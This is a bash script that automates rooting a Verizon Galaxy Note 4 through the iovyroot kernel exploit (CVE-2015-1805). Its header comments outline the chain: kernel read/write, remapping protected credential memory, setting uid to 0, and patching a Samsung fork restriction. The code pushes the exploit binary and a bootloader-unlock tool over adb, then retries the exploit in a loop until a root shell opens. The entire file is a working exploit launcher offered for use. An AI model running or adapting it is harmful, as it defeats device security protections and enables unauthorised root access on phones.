#!/usr/bin/env bash
# root_note4.sh — one-shot root shell for the Verizon Galaxy Note 4
# (SM-N910V, Android 5.1.1, build N910VVRU2BPA1, kernel 3.10.40-6482667)
#
# Chain used (iovyroot, CVE-2015-1805):
#   1. pipe-based kernel R/W via the iovyroot race (retried until it lands)
#   2. flip the 1MB section mapping of the RO cred pool to RW
#   3. force an ASID-rollover TLB flush (fork storm)
#   4. patch current cred in place: uid/euid/fsuid = 0
#   5. flip .rodata + overwrite the "/data/" deny string of SEC_RESTRICT_FORK
#   6. execl /system/bin/sh -> interactive ROOT shell
#
# Usage:  ./root_note4.sh
# Needs:  adb on PATH, usb debugging enabled and authorised, and the exploit
#         binary iovyroot_n4_bin next to this script.
# Press Ctrl-C to leave the loop.

set -u
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
BIN="$HERE/iovyroot_n4_bin"
DEV=/data/local/tmp/iovy

msg() { printf '\033[1;32m[root-note4]\033[0m %s\n' "$*"; }

# wait until adb answers AND Android has finished booting (sys.boot_completed=1,
# uptime >= 45s) — firing the exploit during boot makes the heapspray crash the kernel
booted() {
  adb shell true >/dev/null 2>&1 || return 1
  local up bc
  up=$(adb shell cat /proc/uptime 2>/dev/null | tr -d '\r' | cut -d. -f1)
  bc=$(adb shell getprop sys.boot_completed 2>/dev/null | tr -d '\r')
  [ -n "$up" ] && [ "$up" -ge 45 ] 2>/dev/null && [ "$bc" = "1" ]
}

reconnect() {
  # gvfs's MTP backend (gvfsd-mtp) probes the phone over libmtp and flips it to
  # MTP mode, which drops adb — keep it dead so the USB link stays adb-only.
  pkill -x gvfsd-mtp 2>/dev/null
  pkill -x gvfs-mtp-volume 2>/dev/null
  adb start-server >/dev/null 2>&1
  for _ in $(seq 1 60); do
    if booted; then return 0; fi
    adb kill-server >/dev/null 2>&1
    sleep 1
    adb start-server >/dev/null 2>&1
    sleep 3
  done
  return 1
}

if [ ! -f "$BIN" ]; then
  echo "error: missing $BIN (compile it from iovyroot_n4/ first)" >&2
  exit 1
fi

msg "waiting for the device (adb)..."
until reconnect; do msg "device still offline, retrying..."; sleep 2; done
sleep 5

msg "pushing exploit -> $DEV"
adb push "$BIN" "$DEV" >/dev/null || { msg "push failed"; exit 1; }
adb shell "chmod 755 $DEV" >/dev/null 2>&1

# if the bootloader-unlock tool is around, push it too so it's ready in the root shell
UNLOCK=""
for cand in "$HERE/samsung_unlock_n4-fix" \
            "$HERE/../note4-root/unlock-tool/samsung_unlock_n4-fix" \
            "$HERE/../note4-root-exploit/samsung_unlock_n4-fix"; do
  if [ -f "$cand" ]; then UNLOCK="$cand"; break; fi
done
if [ -n "$UNLOCK" ]; then
  adb push "$UNLOCK" /data/local/tmp/samsung_unlock_n4-fix >/dev/null 2>&1 && \
    adb shell "chmod 777 /data/local/tmp/samsung_unlock_n4-fix; chown root.root /data/local/tmp/samsung_unlock_n4-fix" >/dev/null 2>&1 && \
    msg "pushed unlock tool: /data/local/tmp/samsung_unlock_n4-fix (run it from the root shell)"
fi

attempt=0
while true; do
  attempt=$((attempt + 1))
  msg "attempt $attempt: running exploit (a lost race is normal, it retries)..."
  # -t puts a pty behind the adb shell so the interactive root shell is usable.
  # On success the exploit execs /system/bin/sh as uid 0 -> you get a root shell
  # in this terminal. Exit the shell (or Ctrl-C here) to stop.
  adb shell -t "cd /data/local/tmp && $DEV"
  rc=$?
  msg "shell / attempt ended (rc=$rc); retrying (Ctrl-C to quit)..."
  reconnect || true
  sleep 1
done
